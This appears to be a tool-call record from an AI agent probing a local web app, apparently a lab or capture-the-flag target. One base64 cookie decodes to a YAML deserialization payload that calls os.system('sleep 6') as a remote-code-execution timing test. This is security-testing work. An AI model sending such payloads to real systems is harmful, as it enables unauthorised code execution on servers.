# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ck_json_dict","params":{"headers":{"Cookie":"bookmarks=W3sibmFtZSI6ICJBQUEiLCAidXJsIjogImh0dHA6Ly8xMjcuMC4wLjE6MzI5ODMvYWJvdXQifV0=; user=u1"},"method":"GET","timeout":15,"url":"http://127.0.0.1:32983/list"},"reason":"确认 item 字段名与渲染","tool_name":"do_http_request"},{"identifier":"ck_yaml_sleep","params":{"headers":{"Cookie":"bookmarks=ISFweXRob24vb2JqZWN0L2FwcGx5Om9zLnN5c3RlbSBbInNsZWVwIDYiXQ==; user=u1"},"method":"GET","timeout":20,"url":"http://127.0.0.1:32983/list"},"reason":"YAML 反序列化 RCE 的区分性实验（sleep 6 时延）","tool_name":"do_http_request"}],"identifier":"dict_and_yaml_test"}
```

